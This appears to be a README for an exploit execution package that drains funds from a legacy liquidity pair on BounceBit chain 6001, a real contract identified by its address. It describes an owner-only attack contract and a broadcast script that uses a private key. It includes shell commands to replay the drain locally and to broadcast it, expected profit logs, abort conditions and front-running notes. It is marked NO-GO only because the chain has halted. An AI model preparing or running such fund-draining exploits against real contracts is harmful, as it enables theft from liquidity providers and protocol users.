# EX-352 — BabyBoom legacy pair round-trip (BounceBit 6001)

**Status: NO-GO (chain permanently halted; max extractable ~$0.0014 < $5).**
This package is a complete, guarded, reproducible path for auditability. Default mode is
dry-run/local exact-snapshot replay; broadcast requires explicit `CONFIRM_BROADCAST=YES` but
**cannot** succeed because BounceBit Chain produces no blocks.

## Addresses (BounceBit chain id 6001, snapshot block 20697260)

| Role | Address |
|---|---|
| Factory proxy | `0x0dB9ea3c097fC9fD709da54aA1eFcd6FFb3DdE2C` |
| Legacy pair implementation (beacon 0x8E46) | `0xAe5Eea92FbB3E6cc3a3cCa53D71eC34223318D63` (4,813 B, keccak `0x01309522b98033260eec4d8ab6339e8e93afc969fd8ed52a77009100c4fc8b94`) |
| Shutdown pair implementation (beacon 0x84e6) | `0xd5f2220E1c98e856546C91A1d92f91d612870094` (3,049 B, keccak `0x33a24cd2cde8455f04dd3fadf9e7a59fafc9277197172dfeae9a88ed023d9afd`) |
| Old beacon | `0x8E46A3348638555DE0D53beCB5e518977df31F80` (owner 0xCDf40a...) |
| New beacon | `0x84E6b2F7D3f039B812379F0A10ebA20CEB0Fb5Cb` (owner 0xCDf40a...) |
| Top legacy pair | `0x0EE6088C003c73cC072888aCdb9892b84A28664B` (token `0xe821e0367e02B09F146EF18D9F54F073ef409B75`) |
| Second legacy pair | `0xA2d9876Cd7216bB350F8a2881a9B9Ad3250825Ae` (token `0x5Af2425B72F21DC9D25c4B2d4a00f353239e8E7A`) |

Snapshot block **20697260**, hash
`0x7090edc20d9393163919549f1391c792a11eea50a21097db477d2cdbcffe163b`, timestamp
`2026-08-19T21:02:35Z`. BounceBit Chain permanently halted/sunset (block production stopped
2026-08-20; public RPC/explorer now end at snapshot block 20697260). See
`../evidence/chain_halt_evidence.md`.

## What the script does

- `BabyBoomExploit` (`src/BabyBoomExploit.sol`): owner-only `attack(pair, token, x)` does
  `pair.swap{value: x}(true, x, 0, max)` → `token.approve(pair, max)` →
  `pair.swap(false, balanceOf(token), 0, max)` → forwards all BB + tokens to owner.
- `AttackScript` (`script/Attack.s.sol`): reads `PRIVATE_KEY` from env via `vm.envUint`,
  requires chain id 6001, requires `block.number > 20697260` (aborts on the halted snapshot),
  requires pair balance unchanged `328601900185222503` wei, then broadcasts deploy +
  `attack{value: 2.794616079539513687 BB}(0x0EE6..., 0xe821..., X)`.
- `run.sh` default dry-run executes `test/BabyBoomSnapshot.t.sol` with exact live runtime
  bytecode and exact snapshot storage/state (no network needed). Verified result: pair starts
  `328601900185222503` wei and ends `0` wei; attacker profit `328601900185222503` wei with
  capital `x=2794616079539513687` wei. Negative control: new impl `0xd5f2` swap reverts.

## Environment variables (names only; never commit values)

```bash
export RPC_URL="https://fullnode-mainnet.bouncebitapi.com"  # or explorer eth-rpc proxy; chain is halted
export PRIVATE_KEY="..."                                    # only in your local shell; never in files/commands
```

## Commands

### 1) Dry-run / local exact-snapshot replay (default)

```bash
cd execution-campaign/reports/EX-352-babyboom-curve-roundtrip/broadcast
./run.sh
```

Expected: both tests pass; `test_live_exact_state_drain_logged` logs
`pair_initial_balance: 328601900185222503`, `capital_x: 2794616079539513687`,
`profit_wei: 328601900185222503`, `pair_after_balance: 0`; negative test
`test_negative_new_impl_swap_reverts` passes.

### 2) Broadcast attempt (NOT POSSIBLE / NOT RECOMMENDED)

```bash
CONFIRM_BROADCAST=YES ./submit.sh
```

`submit.sh` requires `CONFIRM_BROADCAST=YES`, `RPC_URL`, `PRIVATE_KEY`, checks chain id 6001,
then invokes `run.sh --broadcast`, which runs `forge script ... --broadcast`. On the halted
chain this cannot be included; `AttackScript` aborts because `block.number` is not > 20697260.

## Preflight / abort conditions

- Chain id == 6001; `block.number > 20697260` (chain must have restarted, which is impossible per
  official announcement); pair native balance exactly `328601900185222503` wei; sender balance
  >= `X + 0.01 BB` (capital + gas; actual X=2.7946 BB, gas ~0.0035 BB).
- New impl pairs (340 at beacon 0x84e6) revert `Forbidden` on swap; sweep `0xfcb509e0` sends only
  to fixed `0x7081BBD9a65a60D3D89F8fbC7679235A120Ab99c` — not called.
- If state changed (pair emptied by another actor or upgraded beacon), tx reverts atomically;
  worst-case loss is gas only (~0.0035 BB = $0.000011 if chain produced blocks).

## Private mempool / ordering

No mempool exists because no block producer is operating; BounceBit Chain is halted at snapshot
block 20697260. Historically (if live) it was a single-sequencer EVM with no private relay;
mitigation would be a single atomic contract tx (buy+approve+sell in one tx). Copycats cannot
act on a halted chain.

## Rollback / exit plan

No funds are escrowed. The helper is owner-only; if deployed and attack fails, it holds zero
balance (atomic revert). If chain were live and first swap succeeded but second failed inside
the same tx, the whole tx reverts. Do not deploy on any chain claiming to be BounceBit without
re-verifying chain id and state.

## Explorer links

- Pair: https://explorer.bouncebit.io/address/0x0EE6088C003c73cC072888aCdB9892B84a28664b
- Impl: https://explorer.bouncebit.io/address/0xAe5Eea92FbB3E6cc3a3cCa53D71eC34223318D63
- Beacon: https://explorer.bouncebit.io/address/0x8E46A3348638555DE0D53beCB5e518977df31F80

## Evidence

`../evidence/` contains `live_state_raw.json`, `all_pairs_balances.json`,
`beacons_and_totals.json`, `explorer_stats.json`, `block_header_raw.json`,
`extra_checks.json`, `local_poc_run.log`, `poc_test_source.sol`, `calculations.json`,
`chain_halt_evidence.md`, `dossier_reconciliation.md`, `broadcast_dryrun.log`.
